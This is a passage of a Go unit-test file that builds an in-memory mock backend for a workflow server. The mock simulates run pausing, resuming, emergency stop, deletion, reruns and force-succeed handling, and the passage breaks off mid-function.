package server_test

import (
	"archive/zip"
	"bufio"
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/coder/websocket"
	"github.com/dapr/go-sdk/service/common"
	"github.com/lonegunmanb/golden"
	"github.com/lonegunmanb/sofa/internal/actor/config"
	"github.com/lonegunmanb/sofa/internal/actor/run"
	"github.com/lonegunmanb/sofa/internal/checkpoint"
	appcfg "github.com/lonegunmanb/sofa/internal/config"
	"github.com/lonegunmanb/sofa/internal/mcpserver"
	"github.com/lonegunmanb/sofa/internal/plan"
	"github.com/lonegunmanb/sofa/internal/planner"
	"github.com/lonegunmanb/sofa/internal/server"
	"github.com/lonegunmanb/sofa/internal/session"
	"github.com/lonegunmanb/sofa/internal/worker/runner"
	"github.com/lonegunmanb/sofa/nib/artifact"
	"github.com/lonegunmanb/sofa/nib/blob"
	nibworker "github.com/lonegunmanb/sofa/nib/worker"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
	"github.com/zclconf/go-cty/cty"
)

func boolPtr(v bool) *bool { return &v }

const expectedCSPHeader = "sandbox allow-scripts; default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; connect-src 'none'; form-action 'none'; frame-ancestors 'self'"

// memBackend implements server.Backend deterministically in memory for Tier 1 unit tests.
type memBackend struct {
	mu sync.Mutex

	runs         map[string]*run.GetRunStateResp
	runSummaries map[string]run.RunSummary
	nodes        map[string]*run.GetNodeStateResp // key: runID + "\x00" + nodeAddr
	envs         map[string]config.EnvEntry       // key: scope|ns|runID|name
	secrets      map[string]secretRecord          // key: scope|ns|runID|name
	vars         map[string]storedTestVar         // key: scope|ns|runID|name
	startCalls   []run.StartRunReq
	// divergeAdmissions mirrors the RunActor-owned diverge admission fence so API tests can
	// exercise the reservation/commit/release lifecycle deterministically.
	divergeAdmissions map[string]memDivergeAdmission
	divergeFenceSeq   uint64
	divergeOpSeq      uint64
	// divergeOps mirrors OperatorActor's durable idempotent diverge operation records so server
	// restart reconciliation tests can share one durable backend across server instances.
	divergeOps map[string]run.DivergeOperationRecord
	// startRunParked models RunActor admitting a plan upload and then parking it because a
	// global pause committed before its first reconcile dispatch.
	startRunParked    bool
	pauseCalls        []string
	resumeCalls       []string
	resumeQueued      bool
	failedResumeCalls []run.ResumeFailedNodeReq
	failedResumeErr   map[string]error
	forceSucceedCalls []run.ForceSucceedNodeReq
	forceSucceedErr   map[string]error
	forceSucceedResp  *run.ForceSucceedNodeResp
	nextGeneration    uint64
	// resumeErr / resumeResp inject a late RunActor refusal after the resume preflight passed.
	resumeErr        error
	resumeResp       *run.ResumeRunResp
	systemPause      *run.SystemPauseState
	systemPauses     []run.SystemPauseReq
	systemResumes    int
	systemGeneration uint64
	// E-Stop worker fan-out and registry latch test hooks.
	estopWorkerAcks          map[string]*nibworker.EmergencyStopResp
	estopWorkerErrs          map[string]error
	estopWorkerHook          func(ctx context.Context, appID string)
	estopWorkerCalls         []string
	estopWorkerGenerations   []uint64
	registryEstopCalls       []bool
	registryEstopGenerations []uint64
	registryEstopReason      string
	registryEstopErr         error
	registryEstopFailures    int
	registryEstopHook        func(enabled bool, generation uint64)
	registryEstopApplied     bool
	registryEstopAppliedGen  uint64
	registryEstopAppliedOn   bool
	recordedEstopOutcomes    []run.RecordWorkerEstopOutcomesReq
	// systemPauseStatusCalls/systemPauseStatusHook/systemPauseStatusErr model a durable pause
	// committed (or becoming unreadable) between an admission preflight and its late re-check.
	systemPauseStatusCalls int
	systemPauseStatusHook  func(call int)
	systemPauseStatusErr   error
	// startRunErr injects a RunActor admission failure after REST preflight/blob staging.
	startRunErr error
	deleteCalls []string
	// deleteNoWaitCalls records the async flag forwarded by the REST/MCP surface.
	deleteNoWaitCalls []bool
	rerunCalls        []run.RerunNodeReq
	// rerunErr / rerunResp inject a late RunActor rerun refusal after the preflight passed.
	rerunErr    error
	rerunResp   *run.RerunNodeResp
	submitCalls []run.SubmitDecisionReq
	// submitTrapCalls records RunActor-owned trap replies, which must never travel the node path.
	submitTrapCalls []run.SubmitTrapDecisionReq
	interjectCalls  []run.EnqueueInterjectionReq
	listRunCalls    int
	// getRunStateCalls / getNodeStateCalls record the exact single-card read path exercised by the
	// O(1) deep-link lookup so the test can prove no ListDecisions fan-out occurred.
	getRunStateCalls  []string
	getNodeStateCalls []string
	externallyMerged  map[string]bool // key: runID + "\x00" + nodeAddr
	invalidDecision   map[string]error
	// boardInterjectErr and nodeStateErr inject transport-shaped (message-only) failures so the
	// REST error mapping is proven to survive the Dapr gRPC boundary that drops sentinel identity.
	boardInterjectErr map[string]error // key: nodeAddr
	nodeStateErr      map[string]error // key: nodeAddr
	// runTrapCards mirrors RunActor.TrapDecisions: trap gates parked on the run rather than on a
	// NodeActor, which is where merge hosts and closed-PR workers keep theirs.
	runTrapCards map[string][]run.DecisionCard // key: canonical nodeAddr
	// decisionCards seeds run-level cards without a NodeActor projection, keyed by runID.
	decisionCards map[string][]run.DecisionCard
	// decisionCalls / decisionRunIDs record the actor fan-out the handler actually issued.
	decisionCalls  []run.ListDecisionsReq
	decisionRunIDs []string
	// decisionErrs injects a per-run actor failure so unscoped fan-out partial failure is testable.
	decisionErrs map[string]error
	// decisionIgnoreStatus makes ListDecisions return every seeded card regardless of the request
	// scope, so the handler's own defensive card filter becomes observable.
	decisionIgnoreStatus bool
	// runStateErr injects a message-only transport failure for GetRunState so the scoped error
	// policy is provable without a real Dapr sidecar.
	runStateErr map[string]error
	// listRunsErr injects a registry failure so the unscoped decision fan-out contract is provable.
	listRunsErr error
	// sidecarAskResp / sidecarGetResp / sidecarResetResp inject the worker daemon answers of the
	// read-only sidecar boundary; the matching Err fields inject business or transport failures.
	sidecarAskResp   *runner.SidecarAskResponse
	sidecarAskErr    error
	sidecarGetResp   *runner.SidecarGetResponse
	sidecarGetErr    error
	sidecarResetResp *runner.SidecarResetResponse
	sidecarResetErr  error
	// sidecarWorkerAppIDs records the lease-derived worker app id each sidecar call addressed.
	sidecarWorkerAppIDs []string
	sidecarAskCalls     []runner.SidecarAskRequest
}

type secretRecord struct {
	meta  config.SecretMeta
	value string
}

// storedTestVar mirrors one ConfigActor tier entry for the in-memory test backend.
type storedTestVar struct {
	value     json.RawMessage
	sensitive bool
}

func newMemBackend() *memBackend {
	return &memBackend{
		runs:              make(map[string]*run.GetRunStateResp),
		runSummaries:      make(map[string]run.RunSummary),
		nodes:             make(map[string]*run.GetNodeStateResp),
		envs:              make(map[string]config.EnvEntry),
		secrets:           make(map[string]secretRecord),
		externallyMerged:  make(map[string]bool),
		invalidDecision:   make(map[string]error),
		boardInterjectErr: make(map[string]error),
		nodeStateErr:      make(map[string]error),
		runTrapCards:      make(map[string][]run.DecisionCard),
		decisionCards:     make(map[string][]run.DecisionCard),
		decisionErrs:      make(map[string]error),
		runStateErr:       make(map[string]error),
		divergeOps:        make(map[string]run.DivergeOperationRecord),
	}
}

func cfgKey(scope config.Scope, ns, runID, name string) string {
	return string(scope) + "|" + config.NormalizeNamespace(ns) + "|" + runID + "|" + name
}

func (b *memBackend) ListRuns(_ context.Context, req *run.ListRunsReq) (*run.ListRunsResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.listRunCalls++
	if b.listRunsErr != nil {
		return nil, b.listRunsErr
	}
	out := make([]run.RunSummary, 0, len(b.runSummaries))
	for _, s := range b.runSummaries {
		if req != nil && req.Namespace != "" && s.Namespace != req.Namespace {
			continue
		}
		if req != nil && req.Status != "" && s.Status != req.Status {
			continue
		}
		out = append(out, s)
	}
	return &run.ListRunsResp{Runs: out}, nil
}

func (b *memBackend) StartRun(_ context.Context, req *run.StartRunReq) (*run.StartRunResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if req.DivergeAdmission != nil {
		if rej := b.commitMemDivergeAdmissionLocked(req.DivergeAdmission); rej != nil {
			delete(b.divergeAdmissions, req.DivergeAdmission.Token)
			return &run.StartRunResp{
				Accepted:     false,
				RunID:        req.RunID,
				Status:       run.RunStatusFailed,
				ErrorCode:    rej.ErrorCode,
				StableCode:   rej.StableCode,
				ErrorMessage: rej.ErrorMessage,
				ErrorMeta:    rej.ErrorMeta,
			}, nil
		}
		// The child owns fence settlement: once its admission decision is made (accepted or
		// rejected below) the source reservation is released. The server never releases an
		// ambiguous StartRun reply on the child's behalf.
		defer delete(b.divergeAdmissions, req.DivergeAdmission.Token)
	}
	b.startCalls = append(b.startCalls, *req)
	if b.startRunErr != nil {
		return nil, b.startRunErr
	}
	if req.SingleUse {
		if _, exists := b.runs[req.RunID]; exists {
			return nil, fmt.Errorf("%w: run %q was already created by a spent upload ticket", run.ErrRunConflict, req.RunID)
		}
	}
	ns := req.Namespace
	if ns == "" {
		ns = run.DefaultNamespace
	}
	now := time.Now().UTC()
	b.runSummaries[req.RunID] = run.RunSummary{
		RunID:           req.RunID,
		Namespace:       ns,
		Status:          run.RunStatusRunning,
		PlanBlobKey:     req.PlanBlobKey,
		PlanSHA256:      req.PlanSHA256,
		CreatedAt:       now,
		UpdatedAt:       now,
		CreatedBy:       req.CreatedBy,
		MCPLineageDepth: req.MCPLineageDepth,
	}
	b.runs[req.RunID] = &run.GetRunStateResp{
		RunID:            req.RunID,
		Namespace:        ns,
		Status:           run.RunStatusRunning,
		PlanBlobKey:      req.PlanBlobKey,
		PlanSHA256:       req.PlanSHA256,
		CreatedAt:        now,
		UpdatedAt:        now,
		CreatedBy:        req.CreatedBy,
		MCPLineageDepth:  req.MCPLineageDepth,
		Lineage:          req.Lineage,
		DivergeOperation: req.DivergeOperation,
	}
	return &run.StartRunResp{
		Accepted: true,
		Parked:   b.startRunParked,
		RunID:    req.RunID,
		Status:   run.RunStatusRunning,
	}, nil
}

func (b *memBackend) GetRunState(_ context.Context, runID string) (*run.GetRunStateResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.getRunStateCalls = append(b.getRunStateCalls, runID)
	if err, ok := b.runStateErr[runID]; ok {
		return nil, err
	}
	st, ok := b.runs[runID]
	if !ok {
		return nil, run.ErrRunNotFound
	}
	cp := *st
	return &cp, nil
}

func (b *memBackend) PauseRun(_ context.Context, runID string, req *run.PauseRunReq) (*run.PauseRunResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	st, ok := b.runs[runID]
	if !ok {
		return nil, run.ErrRunNotFound
	}
	label := "none"
	if req != nil {
		if req.Immediate {
			label = "immediate"
		} else if req.GraceSeconds != nil {
			label = strconv.Itoa(*req.GraceSeconds)
		}
	}
	b.pauseCalls = append(b.pauseCalls, runID+":"+label)
	source := run.PauseSourceManual
	if req != nil && req.PauseSource == run.PauseSourceGlobal {
		source = run.PauseSourceGlobal
	}
	if source == run.PauseSourceGlobal && memIsTerminal(st.Status) {
		return &run.PauseRunResp{Paused: false, RunID: runID, Status: st.Status, Skipped: true}, nil
	}
	if source == run.PauseSourceGlobal && st.ManualPaused && st.PauseSource != run.PauseSourceGlobal {
		return &run.PauseRunResp{Paused: false, RunID: runID, Status: st.Status, PauseSource: st.PauseSource, Skipped: true}, nil
	}
	st.ManualPaused = true
	st.PauseSource = source
	if label == "immediate" {
		st.Status = run.RunStatusPaused
	} else {
		st.Status = run.RunStatusPausing
	}
	if sum, exists := b.runSummaries[runID]; exists {
		sum.Status = st.Status
		sum.PauseSource = source
		b.runSummaries[runID] = sum
	}
	return &run.PauseRunResp{Paused: true, RunID: runID, Status: st.Status, PauseSource: source}, nil
}

func (b *memBackend) ResumeRun(ctx context.Context, runID string) (*run.ResumeRunResp, error) {
	return b.ResumeRunWithReq(ctx, runID, &run.ResumeRunReq{})
}

func (b *memBackend) ResumeRunWithReq(_ context.Context, runID string, req *run.ResumeRunReq) (*run.ResumeRunResp, error) {
	source := run.PauseSourceManual
	if req != nil && strings.TrimSpace(req.Source) != "" {
		source = req.Source
	}
	return b.resumeWithSourceReq(runID, source, req)
}

func (b *memBackend) resumeWithSource(runID, source string) (*run.ResumeRunResp, error) {
	return b.resumeWithSourceReq(runID, source, nil)
}

func (b *memBackend) resumeWithSourceReq(runID, source string, req *run.ResumeRunReq) (*run.ResumeRunResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	st, ok := b.runs[runID]
	if !ok {
		return nil, run.ErrRunNotFound
	}
	if source != run.PauseSourceGlobal && source != run.PauseSourceEstop && b.memDivergeFenceActiveLocked(runID) {
		return &run.ResumeRunResp{
			Resumed:      false,
			RunID:        runID,
			Status:       st.Status,
			Revision:     st.Revision,
			ErrorCode:    run.ErrCodeConflict,
			StableCode:   run.ErrCodeInvalidState,
			ErrorMessage: "a diverged child admission is in progress; retry the control operation",
			ErrorMeta:    &run.ErrorMeta{RunID: runID, ActualStatus: string(st.Status), Retryable: boolPtr(true)},
		}, nil
	}
	b.resumeCalls = append(b.resumeCalls, runID)
	if b.resumeErr != nil {
		return nil, b.resumeErr
	}
	if b.resumeResp != nil {
		return b.resumeResp, nil
	}
	if req != nil {
		if req.ExpectedRevision != 0 && req.ExpectedRevision != st.Revision {
			expected, actual := req.ExpectedRevision, st.Revision
			return &run.ResumeRunResp{
				Resumed:      false,
				RunID:        runID,
				Status:       st.Status,
				ErrorCode:    run.ErrCodeConflict,
				StableCode:   run.ErrCodeStaleGeneration,
				ErrorMessage: fmt.Sprintf("stale run revision: expected %d, actual %d", expected, actual),
				ErrorMeta: &run.ErrorMeta{
					ExpectedRevision: &expected,
					ActualRevision:   &actual,
					ActualStatus:     string(st.Status),
					Retryable:        boolPtr(false),
				},
			}, nil
		}
		if expected := strings.ToUpper(strings.TrimSpace(req.ExpectedStatus)); expected != "" && !strings.EqualFold(expected, string(st.Status)) {
			return &run.ResumeRunResp{
				Resumed:      false,
				RunID:        runID,
				Status:       st.Status,
				ErrorCode:    run.ErrCodeConflict,
				StableCode:   run.ErrCodeInvalidState,
				ErrorMessage: fmt.Sprintf("unexpected run status: expected %s, actual %s", expected, st.Status),
				ErrorMeta: &run.ErrorMeta{
					ExpectedStatus: expected,
					ActualStatus:   string(st.Status),
					Retryable:      boolPtr(false),
				},
			}, nil
		}
	}
	if source == run.PauseSourceGlobal {
		if st.PauseSource != run.PauseSourceGlobal || memIsTerminal(st.Status) || (st.ManualPaused && st.PauseSource != run.PauseSourceGlobal) {
			return &run.ResumeRunResp{Resumed: false, RunID: runID, Status: st.Status, PauseSource: st.PauseSource, Skipped: true}, nil
		}
	}
	st.ManualPaused = false
	st.PauseSource = ""
	st.Status = run.RunStatusRunning
	st.Revision++
	if sum, exists := b.runSummaries[runID]; exists {
		sum.Status = st.Status
		sum.PauseSource = ""
		b.runSummaries[runID] = sum
	}
	return &run.ResumeRunResp{Resumed: true, RunID: runID, Status: st.Status, Queued: b.resumeQueued, Revision: st.Revision}, nil
}

func memIsTerminal(status run.RunStatus) bool {
	switch status {
	case run.RunStatusFailed, run.RunStatusSucceeded,
		run.RunStatusDeleting, run.RunStatusDeleted:
		return true
	default:
		return false
	}
}

func (b *memBackend) GetSystemPauseStatus(_ context.Context) (*run.SystemPauseResp, error) {
	b.mu.Lock()
	b.systemPauseStatusCalls++
	call := b.systemPauseStatusCalls
	hook := b.systemPauseStatusHook
	var resp *run.SystemPauseResp
	var readErr error
	if b.systemPauseStatusErr != nil {
		readErr = b.systemPauseStatusErr
	} else {
		resp = b.buildSystemPauseRespLocked(nil, nil)
	}
	b.mu.Unlock()
	if hook != nil {
		hook(call)
	}
	return resp, readErr
}

func (b *memBackend) setSystemPauseStatusErr(err error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.systemPauseStatusErr = err
}

func (b *memBackend) SystemPause(_ context.Context, req *run.SystemPauseReq) (*run.SystemPauseResp, error) {
	if req == nil {
		req = &run.SystemPauseReq{}
	}
	if req.Immediate && req.GraceSeconds != nil {
		return &run.SystemPauseResp{ErrorCode: run.ErrCodeInvalidInput, ErrorMessage: "immediate and grace_seconds are mutually exclusive"}, nil
	}
	if req.GraceSeconds != nil && *req.GraceSeconds <= 0 {
		return &run.SystemPauseResp{ErrorCode: run.ErrCodeInvalidInput, ErrorMessage: "invalid grace_seconds"}, nil
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	b.systemPauses = append(b.systemPauses, *req)
	now := time.Now().UTC()
	lock := &run.SystemPauseState{
		Paused:       true,
		Reason:       req.Reason,
		GraceSeconds: req.GraceSeconds,
		Immediate:    req.Immediate,
		PausedAt:     now,
		UpdatedAt:    now,
	}
	if b.systemPause != nil && b.systemPause.Paused && !b.systemPause.PausedAt.IsZero() {
		lock.PausedAt = b.systemPause.PausedAt
	}
	b.systemPause = lock
	affected := make([]string, 0)
	for id, st := range b.runs {
		if memIsTerminal(st.Status) {
			continue
		}
		if st.ManualPaused && st.PauseSource != run.PauseSourceGlobal {
			continue
		}
		if st.PauseSource == run.PauseSourceGlobal && (st.Status == run.RunStatusPaused || st.Status == run.RunStatusPausing) {
			continue
		}
		st.ManualPaused = true
		st.PauseSource = run.PauseSourceGlobal
		if req.Immediate {
			st.Status = run.RunStatusPaused
		} else {
			st.Status = run.RunStatusPausing
		}
		if sum, exists := b.runSummaries[id]; exists {
			sum.Status = st.Status
			sum.PauseSource = run.PauseSourceGlobal
			b.runSummaries[id] = sum
		}
		affected = append(affected, id)
	}
	sort.Strings(affected)
	return b.buildSystemPauseRespLocked(affected, nil), nil
}

func (b *memBackend) SystemEmergencyStop(_ context.Context, req *run.SystemEmergencyStopReq) (*run.SystemPauseResp, error) {
	if req == nil {
		req = &run.SystemEmergencyStopReq{}
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	now := time.Now().UTC()
	b.systemGeneration++
	lock := &run.SystemPauseState{
		Paused:     true,
		EStop:      true,
		Generation: b.systemGeneration,
		Reason:     req.Reason,
		Immediate:  true,
		PausedAt:   now,
		UpdatedAt:  now,
	}
	if b.systemPause != nil && b.systemPause.Paused && !b.systemPause.PausedAt.IsZero() {
		lock.PausedAt = b.systemPause.PausedAt
	}
	b.systemPause = lock
	affected := make([]string, 0)
	for id, st := range b.runs {
		if memIsTerminal(st.Status) {
			continue
		}
		if st.ManualPaused && st.PauseSource != run.PauseSourceGlobal && st.PauseSource != run.PauseSourceEstop {
			continue
		}
		st.ManualPaused = true
		st.PauseSource = run.PauseSourceEstop
		st.Status = run.RunStatusPaused
		if sum, exists := b.runSummaries[id]; exists {
			sum.Status = st.Status
			sum.PauseSource = run.PauseSourceEstop
			b.runSummaries[id] = sum
		}
		affected = append(affected, id)
	}
	sort.Strings(affected)
	return b.buildSystemPauseRespLocked(affected, nil), nil
}

func (b *memBackend) DispatchWorkerEmergencyStop(ctx context.Context, appID string, req *nibworker.EmergencyStopReq) (*nibworker.EmergencyStopResp, error) {
	b.mu.Lock()
	b.estopWorkerCalls = append(b.estopWorkerCalls, appID)
	var generation uint64
	if req != nil {
		generation = req.Generation
	}
	b.estopWorkerGenerations = append(b.estopWorkerGenerations, generation)
	hook := b.estopWorkerHook
	ack := b.estopWorkerAcks[appID]
	err := b.estopWorkerErrs[appID]
	b.mu.Unlock()
	if hook != nil {
		hook(ctx, appID)
	}
	if err := ctx.Err(); err != nil {
		return nil, err
	}
	if err != nil {
		return nil, err
	}
	if ack != nil {
		cp := *ack
		return &cp, nil
	}
	return &nibworker.EmergencyStopResp{Accepted: true, ProcessID: "proc-" + appID}, nil
}

func (b *memBackend) SetRegistryEmergencyStop(_ context.Context, enabled bool, reason string, generation uint64) error {
	var hook func(bool, uint64)
	func() {
		b.mu.Lock()
		defer b.mu.Unlock()
		b.registryEstopCalls = append(b.registryEstopCalls, enabled)
		b.registryEstopGenerations = append(b.registryEstopGenerations, generation)
		hook = b.registryEstopHook
	}()
	if hook != nil {
		hook(enabled, generation)
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.registryEstopFailures > 0 {
		b.registryEstopFailures--
		return errors.New("registry actor unavailable")
	}
	if b.registryEstopErr != nil {
		return b.registryEstopErr
	}
	if b.registryEstopApplied && generation != 0 {
		if generation < b.registryEstopAppliedGen || (generation == b.registryEstopAppliedGen && enabled != b.registryEstopAppliedOn) {
			return fmt.Errorf("%w: generation %d (applied %d)", server.ErrRegistryEmergencyStopStale, generation, b.registryEstopAppliedGen)
		}
	}
	if generation != 0 {
		b.registryEstopApplied = true
		b.registryEstopAppliedGen = generation
		b.registryEstopAppliedOn = enabled
	}
	b.registryEstopReason = reason
	return nil
}

func (b *memBackend) RecordWorkerEstopOutcomes(_ context.Context, req *run.RecordWorkerEstopOutcomesReq) (*run.RecordWorkerEstopOutcomesResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if req == nil {
		return &run.RecordWorkerEstopOutcomesResp{Summary: b.buildSystemPauseRespLocked(nil, nil)}, nil
	}
	b.recordedEstopOutcomes = append(b.recordedEstopOutcomes, *req)
	sp := b.systemPause
	if sp != nil && sp.Paused && sp.EStop && req.Generation != 0 && req.Generation == sp.Generation {
		sp.WorkerEstop = &run.WorkerEstopOutcomes{
			Generation:         req.Generation,
			DiscoveryFailed:    req.DiscoveryFailed,
			DiscoveryError:     req.DiscoveryError,
			WorkerAcks:         append([]run.WorkerEstopAck(nil), req.WorkerAcks...),
			UnreachableWorkers: append([]string(nil), req.UnreachableWorkers...),
			KilledLeases:       req.KilledLeases,
			ReportedAt:         time.Now().UTC(),
		}
	}
	return &run.RecordWorkerEstopOutcomesResp{Summary: b.buildSystemPauseRespLocked(nil, nil)}, nil
}

func (b *memBackend) SystemResume(_ context.Context, _ *run.SystemResumeReq) (*run.SystemPauseResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	b.systemResumes++
	b.systemGeneration++
	b.systemPause = nil
	resumed := make([]string, 0)
	for id, st := range b.runs {
		if (st.PauseSource != run.PauseSourceGlobal && st.PauseSource != run.PauseSourceEstop) || memIsTerminal(st.Status) {
			continue
		}
		if st.ManualPaused && st.PauseSource != run.PauseSourceGlobal && st.PauseSource != run.PauseSourceEstop {
			continue
		}
		st.ManualPaused = false
		st.PauseSource = ""
		st.Status = run.RunStatusRunning
		if sum, exists := b.runSummaries[id]; exists {
			sum.Status = st.Status
			sum.PauseSource = ""
			b.runSummaries[id] = sum
		}
		resumed = append(resumed, id)
	}
	sort.Strings(resumed)
	return b.buildSystemPauseRespLocked(resumed, resumed), nil
}

func (b *memBackend) buildSystemPauseRespLocked(affected, resumed []string) *run.SystemPauseResp {
	resp := &run.SystemPauseResp{AffectedRunIDs: affected, ResumedRunIDs: resumed, Generation: b.systemGeneration}
	if sp := b.systemPause; sp != nil && sp.Paused {
		resp.Paused = true
		resp.EStop = sp.EStop
		resp.Generation = sp.Generation
		if sp.EStop {
			resp.PauseSource = run.PauseSourceEstop
		}
		resp.Reason = sp.Reason
		resp.GraceSeconds = sp.GraceSeconds
		resp.Immediate = sp.Immediate
		resp.UpdatedAt = sp.UpdatedAt
		if !sp.PausedAt.IsZero() {
			at := sp.PausedAt
			resp.PausedAt = &at
		}
		if sp.EStop {
			if sp.WorkerEstop == nil || sp.WorkerEstop.Generation != sp.Generation {
				resp.WorkerEstopStatus = run.WorkerEstopStatusPending
			} else {
				resp.KilledLeases = sp.WorkerEstop.KilledLeases
				resp.WorkerAcks = append([]run.WorkerEstopAck(nil), sp.WorkerEstop.WorkerAcks...)
				resp.UnreachableWorkers = append([]string(nil), sp.WorkerEstop.UnreachableWorkers...)
				resp.WorkerDiscoveryError = sp.WorkerEstop.DiscoveryError
				switch {
				case sp.WorkerEstop.DiscoveryFailed:
					resp.WorkerEstopStatus = run.WorkerEstopStatusDiscoveryFailed
				case len(sp.WorkerEstop.UnreachableWorkers) > 0:
					resp.WorkerEstopStatus = run.WorkerEstopStatusUnreachable
				default:
					resp.WorkerEstopStatus = run.WorkerEstopStatusConfirmed
				}
			}
		}
	}
	for _, st := range b.runs {
		if memIsTerminal(st.Status) || !st.ManualPaused {
			continue
		}
		if st.PauseSource == run.PauseSourceGlobal || st.PauseSource == run.PauseSourceEstop {
			resp.GlobalPausedCount++
		} else {
			resp.ManualPausedCount++
		}
	}
	return resp
}

func (b *memBackend) DeleteRun(_ context.Context, runID string, noWait bool) (*run.DeleteRunResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	if _, ok := b.runs[runID]; !ok {
		return nil, run.ErrRunNotFound
	}
	b.deleteCalls = append(b.deleteCalls, runID)
	b.deleteNoWaitCalls = append(b.deleteNoWaitCalls, noWait)
	if noWait {
		b.runs[runID].Status = run.RunStatusDeleting
		return &run.DeleteRunResp{Deleted: false, Status: run.RunStatusDeleting}, nil
	}
	delete(b.runs, runID)
	delete(b.runSummaries, runID)
	return &run.DeleteRunResp{Deleted: true, Status: run.RunStatusDeleted}, nil
}

func (b *memBackend) RerunNode(_ context.Context, runID string, req *run.RerunNodeReq) (*run.RerunNodeResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	st, ok := b.runs[runID]
	if !ok {
		return nil, run.ErrRunNotFound
	}
	b.rerunCalls = append(b.rerunCalls, *req)
	if b.rerunErr != nil {
		return nil, b.rerunErr
	}
	if b.rerunResp != nil {
		return b.rerunResp, nil
	}
	if b.externallyMerged[runID+"\x00"+req.NodeAddr] {
		// An externally merged commit is irreversible; the refusal reuses the generic
		// ErrRunConflict contract (056b narrowed the guard to external PR merges only).
		return nil, fmt.Errorf("%w: node %s was merged externally and is irreversible", run.ErrRunConflict, req.NodeAddr)
	}
	if n, ok := b.nodes[runID+"\x00"+req.NodeAddr]; ok && req.ClearConversation {
		// Mirror NodeActor archival so the passthrough test observes the conversation split.
		for i := range n.Conversation {
			n.Conversation[i].Archived = true
		}
		n.Conversation = append(n.Conversation, session.ConversationEntry{
			ID:          fmt.Sprintf("divider-%d", len(n.Conversation)+1),
			TimelineSeq: uint64(len(n.Conversation) + 1),
			Epoch:       n.CurrentEpoch,
			Kind:        session.ConversationKindRerunDivider,
			Text:        req.Reason,
			CreatedAt:   time.Now().UTC(),
		})
	}
	st.Status = run.RunStatusRunning
	return &run.RerunNodeResp{Accepted: true, RunStatus: run.RunStatusRunning}, nil
}

func (b *memBackend) ForceSucceedNode(_ context.Context, runID string, req *run.ForceSucceedNodeReq) (*run.ForceSucceedNodeResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	st, ok := b.runs[runID]
	if !ok {
		return nil, run.ErrRunNotFound
	}
	b.forceSucceedCalls = append(b.forceSucceedCalls, *req)
	if b.forceSucceedErr != nil && b.forceSucceedErr[runID] != nil {
		return nil, b.forceSucceedErr[runID]
	}
	if b.forceSucceedResp != nil {
		resp := *b.forceSucceedResp
		return &resp, nil
	}
	node, ok := b.nodes[runID+"\x00"+req.NodeAddr]
	if !ok || node == nil {
		return nil, run.ErrNodeNotFound
	}
	node.Status = run.StatusSucceeded
	node.LastError = ""
	workBranch := "sofa/work/" + runID + "/" + req.NodeAddr
	if sum := findMemNodeSummary(st, req.NodeAddr); sum != nil {
		sum.Status = run.StatusSucceeded
		sum.ErrorMessage = ""
		sum.WorkBranch = workBranch
		sum.CommitSHA = "deadbeef"
		sum.ForceAccepted = true
		sum.ForceAcceptReason = req.Reason
		sum.ForceAcceptSource = req.Source
		sum.ForceAcceptCheckpointSHA = "deadbeef"
		sum.ForceAcceptGatekeeperVerified = !req.AllowUnverifiedGatekeeper
	}
	if st.Status == run.RunStatusFailed {
		st.Status = run.RunStatusRunning
	}
	return &run.ForceSucceedNodeResp{
		Succeeded:          true,
		ForceAccepted:      true,
		RunID:              runID,
		NodeAddr:           req.NodeAddr,
		Status:             run.StatusSucceeded,
		WorkBranch:         workBranch,
		CommitSHA:          "deadbeef",
		AwakenedDownstream: []string{},
		RunStatus:          st.Status,
		CheckpointSeq:      3,
		CheckpointSHA:      "deadbeef",
		GatekeeperVerified: !req.AllowUnverifiedGatekeeper,
	}, nil
}

func (b *memBackend) ResumeFailedNode(_ context.Context, runID string, req *run.ResumeFailedNodeReq) (*run.ResumeFailedNodeResp, error) {
	b.mu.Lock()
	defer b.mu.Unlock()
	st, ok := b.runs[runID]
	if !ok {
		return nil, run.ErrRunNotFound
	}
	if b.memDivergeFenceActiveLocked(runID) {
		return &run.ResumeFailedNodeResp{
			Accepted:     false,
			RunID:        runID,
			NodeAddr:     req.NodeAddr,
			RunStatus:    st.Status,
			ErrorCode:    run.ErrCodeConflict,
			StableCode:   run.ErrCodeInvalidState,
			ErrorMessage: "a diverged child admission is in progress; retry the control operation",
			ErrorMeta:    &run.ErrorMeta{RunID: runID, ActualStatus: string(st.Status), Retryable: boolPtr(true)},
		}, nil
	}
	b.failedResumeCalls = append(b.failedResumeCalls, *req)
	if b.failedResumeErr != nil && b.failedResumeErr[runID] != nil {
		return nil, b.failedResumeErr[runID]
	}
	node, ok := b.nodes[runID+"\x00"+req.NodeAddr]
	if !ok || node == nil {
		return nil, run.ErrNodeNotFound
	}
	sum := findMemNodeSummary(st, req.NodeAddr)
	guidanceID := strings.TrimSpace(req.GuidanceID)
	if guidanceID == "" {
		guidanceID = fmt.Sprintf("resume-msg-%d", len(node.Conversation)+1)
	}
	if node.Status != run.StatusFailed {
		if sum != nil && isAcceptedResumeRetry(sum, req) {
			return &run.ResumeFailedNodeResp{
				Accepted:      true,
				RunID:         runID,
				NodeAddr:      req.NodeAddr,
				Status:        node.Status,
				Generation:    sum.Generation,
				QCRoundBudget: 8,
				CheckpointRef: "ckpt/" + req.NodeAddr,
				GuidanceID:    sum.ResumeGuidanceID,
				RunStatus:     st.Status,
			}, nil
		}
